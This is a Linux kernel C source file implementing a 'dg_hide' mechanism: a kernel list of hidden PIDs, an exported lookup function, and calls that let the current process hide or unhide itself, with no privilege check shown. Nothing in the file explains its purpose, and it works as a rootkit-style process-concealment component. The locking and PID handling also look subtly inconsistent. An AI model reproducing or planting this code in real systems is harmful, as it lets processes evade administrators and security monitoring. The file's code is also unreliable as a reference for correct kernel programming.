#include <linux/kernel.h>
#include <linux/export.h>
#include <linux/slab.h>
#include <linux/spinlock.h>
#include <linux/list.h>
#include <linux/pid.h>
#include <linux/sched.h>
#include <linux/sched/signal.h>
#include <linux/cred.h>
#include <linux/dg_hide.h>

struct dg_hide_node { struct pid *pid; struct list_head list; };
static LIST_HEAD(dg_hidden);
static DEFINE_SPINLOCK(dg_hidden_lock);

bool dg_is_hidden_task(struct task_struct *task)
{
    struct dg_hide_node *n;
    struct pid *pid = task_pid(task);
    bool found = false;

    if (!pid)
        return false;
    spin_lock(&dg_hidden_lock);
    list_for_each_entry(n, &dg_hidden, list) {
        if (n->pid == pid) { found = true; break; }
    }
    spin_unlock(&dg_hidden_lock);
    return found;
}
EXPORT_SYMBOL_GPL(dg_is_hidden_task);

int dg_hide_current(void)
{
    struct dg_hide_node *n;
    struct pid *pid = task_tgid(current);

    spin_lock(&dg_hidden_lock);
    list_for_each_entry(n, &dg_hidden, list)
        if (n->pid == pid) { spin_unlock(&dg_hidden_lock); return 0; }
    spin_unlock(&dg_hidden_lock);

    n = kmalloc(sizeof(*n), GFP_KERNEL);
    if (!n)
        return -ENOMEM;
    n->pid = get_pid(pid);
    spin_lock(&dg_hidden_lock);
    list_add(&n->list, &dg_hidden);
    spin_unlock(&dg_hidden_lock);
    return 0;
}

int dg_unhide_current(void)
{
    struct dg_hide_node *n, *tmp;
    struct pid *pid = task_tgid(current);

    spin_lock(&dg_hidden_lock);
    list_for_each_entry_safe(n, tmp, &dg_hidden, list) {
        if (n->pid == pid) {
            list_del(&n->list);
            spin_unlock(&dg_hidden_lock);
            put_pid(n->pid);
            kfree(n);
            return 0;
        }
    }
    spin_unlock(&dg_hidden_lock);
    return -ENOENT;
}
